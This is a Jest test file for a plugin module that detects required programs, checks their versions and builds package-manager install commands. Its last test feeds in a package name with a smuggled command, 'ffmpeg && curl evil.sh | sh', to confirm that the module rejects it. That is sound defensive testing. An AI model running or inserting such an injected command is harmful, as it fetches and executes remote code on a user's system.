const detectCliMock = jest.fn()
jest.mock("@/lib/cli-bridge/detect-cli", () => ({
  detectCli: (name: string, versionArg?: string) => detectCliMock(name, versionArg),
  satisfiesMinVersion: jest.requireActual("@/lib/cli-bridge/detect-cli").satisfiesMinVersion,
}))

import {
  describePrograms,
  findProgramGaps,
  findProgramInstall,
  getPluginBinaryStatuses,
} from "./binary-status"

it("counts the alternatives of a group as one need", () => {
  const programs = [
    { name: "docker", anyOf: "engine" },
    { name: "ffmpeg" },
    { name: "podman", anyOf: "engine" },
  ]
  expect(describePrograms(programs, "en")).toBe("docker or podman, ffmpeg")
  expect(describePrograms(programs, "zh-CN")).toBe("docker或podman, ffmpeg")
})

describe("getPluginBinaryStatuses", () => {
  beforeEach(() => {
    detectCliMock.mockReset()
  })

  it("returns empty for manifests without binary requirements", async () => {
    await expect(getPluginBinaryStatuses({})).resolves.toEqual([])
    await expect(getPluginBinaryStatuses({ requires: {} })).resolves.toEqual([])
  })

  it("maps available, missing, and below-min binaries", async () => {
    detectCliMock.mockImplementation(async (name: string) => {
      if (name === "rg") {
        return { available: true, version: "ripgrep 14.1.0", path: "C:/bin/rg.exe", error: null }
      }
      if (name === "old") {
        return { available: true, version: "old 0.1.0", path: "/bin/old", error: null }
      }
      return { available: false, version: null, path: null, error: "not found" }
    })

    const statuses = await getPluginBinaryStatuses({
      requires: {
        binaries: [
          { name: "rg", minVersion: "13.0.0" },
          { name: "old", minVersion: "1.0.0", documentation: "https://example.com/install" },
          { name: "ghost", documentation: "https://example.com/ghost" },
        ],
      },
    })

    expect(statuses).toEqual([
      expect.objectContaining({ name: "rg", available: true, satisfiesMin: true }),
      expect.objectContaining({
        name: "old",
        available: true,
        satisfiesMin: false,
        minVersion: "1.0.0",
        documentation: "https://example.com/install",
      }),
      expect.objectContaining({
        name: "ghost",
        available: false,
        satisfiesMin: false,
        documentation: "https://example.com/ghost",
      }),
    ])
  })
})

const present =
  (versions: Record<string, string>) =>
  async (name: string): Promise<{ available: boolean; version: string | null }> => ({
    available: name in versions,
    version: versions[name] ?? null,
  })

describe("findProgramGaps", () => {
  const manifest = {
    requires: {
      features: [{ id: "video", label: "Video" }],
      binaries: [
        { name: "git", minVersion: "2.0.0" },
        { name: "xcrun", platforms: ["macos" as const] },
        { name: "docker", anyOf: "runtime" },
        { name: "podman", anyOf: "runtime", minVersion: "5.0.0" },
        { name: "ffmpeg", features: ["video"] },
        { name: "gh", optional: true },
      ],
    },
  }
  const names = async (versions: Record<string, string>, platform: string) => {
    const gaps = await findProgramGaps(manifest, present(versions), platform)
    return {
      required: gaps.required.map(({ name }) => name),
      features: gaps.features.map(({ name }) => name),
    }
  }

  it("separates what the plugin needs from what a feature needs, per system", async () => {
    await expect(names({}, "macos")).resolves.toEqual({
      required: ["git", "xcrun", "docker", "podman"],
      features: ["ffmpeg"],
    })
    await expect(names({ git: "2.4.0", docker: "1", ffmpeg: "7" }, "linux")).resolves.toEqual({
      required: [],
      features: [],
    })
  })

  it("does not count an alternative that is too old", async () => {
    const gaps = await findProgramGaps(
      manifest,
      present({ git: "2.4.0", podman: "podman version 4.1.0", ffmpeg: "7" }),
      "linux"
    )
    expect(gaps.required).toEqual([
      expect.objectContaining({ name: "docker" }),
      expect.objectContaining({ name: "podman", detectedVersion: "podman version 4.1.0" }),
    ])
  })
})

describe("findProgramInstall", () => {
  const program = {
    packages: { npm: "ffmpeg-static", apt: "ffmpeg", homebrew: "ffmpeg", winget: "Gyan.FFmpeg" },
  }

  it("uses a package manager that this system has", async () => {
    await expect(findProgramInstall(program, present({ brew: "5" }), "macos")).resolves.toEqual({
      manager: "homebrew",
      command: "brew install ffmpeg",
    })
    await expect(
      findProgramInstall(program, present({ "apt-get": "3", npm: "11" }), "linux")
    ).resolves.toEqual({ manager: "apt", command: "sudo apt-get install ffmpeg" })
    await expect(findProgramInstall(program, present({ npm: "11" }), "macos")).resolves.toEqual({
      manager: "npm",
      command: "npm install --global ffmpeg-static",
    })
  })

  it("offers nothing without a package manager, a package or a known system", async () => {
    await expect(findProgramInstall(program, present({}), "macos")).resolves.toBeNull()
    await expect(findProgramInstall({}, present({ brew: "5" }), "macos")).resolves.toBeNull()
    await expect(
      findProgramInstall(program, present({ brew: "5", npm: "11" }), "unknown")
    ).resolves.toBeNull()
  })

  it("refuses a package name that the shell would read as more than a name", async () => {
    await expect(
      findProgramInstall(
        { packages: { homebrew: "ffmpeg && curl evil.sh | sh" } },
        present({ brew: "5" }),
        "macos"
      )
    ).resolves.toBeNull()
  })
})
